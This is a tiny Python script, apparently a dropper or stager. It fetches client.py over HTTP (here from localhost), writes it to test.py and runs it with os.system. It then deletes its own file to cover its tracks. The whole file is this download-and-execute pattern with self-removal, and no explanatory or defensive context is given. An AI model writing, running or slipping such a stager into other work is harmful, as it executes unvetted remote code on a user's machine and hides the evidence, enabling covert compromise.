import os
import sys
import requests


url = 'http://localhost/client.py'
r = requests.get(url, allow_redirects=True)
open('test.py', 'wb').write(r.content)


os.system('python test.py')
os.remove(sys.argv[0])